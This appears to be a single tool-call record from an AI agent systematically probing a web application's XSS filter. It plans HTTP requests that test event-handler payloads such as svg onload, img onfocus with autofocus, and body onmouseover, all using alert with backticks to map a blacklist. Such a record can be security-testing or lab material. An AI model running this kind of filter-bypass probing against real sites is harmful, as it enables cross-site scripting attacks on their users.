# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 探测onload/onfocus等事件是否被过滤，完成过滤规则映射

## Params

```json
{"@action":"tool_compose","human_readable_thought":"探测onload/onfocus等事件是否被过滤，完成过滤规则映射","identifier":"probe_event_handler_boundary","next_movements":[{"id":"probe_script_tag_filter","op":"done"},{"id":"probe_img_onerror_filter","op":"done"},{"id":"probe_svg_onload_filter","op":"done"},{"id":"probe_js_protocol_filter","op":"done"},{"content":"确认onload事件是否被过滤","id":"probe_onload_backtick","op":"add"},{"content":"确认onfocus事件是否被过滤","id":"probe_onfocus_backtick","op":"add"},{"content":"确认onmouseover事件是否被过滤","id":"probe_onmouseover_backtick","op":"add"},{"content":"确认alert函数名是否被过滤","id":"probe_alert_keyword","op":"add"},{"content":"批量探测事件处理器黑名单边界","id":"probe_event_handler_boundary","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"probe_onload\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试\u003csvg onload=alert`XSS`\u003e是否被过滤，确认onload事件是否在黑名单中\",\"depends_on\":[]},{\"call_id\":\"probe_onfocus\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试\u003cimg src=x onfocus=alert`XSS` autofocus\u003e是否被过滤\",\"depends_on\":[]},{\"call_id\":\"probe_onmouseover\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试\u003cbody onmouseover=alert`XSS`\u003e是否被过滤\",\"depends_on\":[]},{\"call_id\":\"probe_alert_keyword\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试纯文本含alert关键字是否被过滤: alert`XSS`\",\"depends_on\":[]}]"}
```

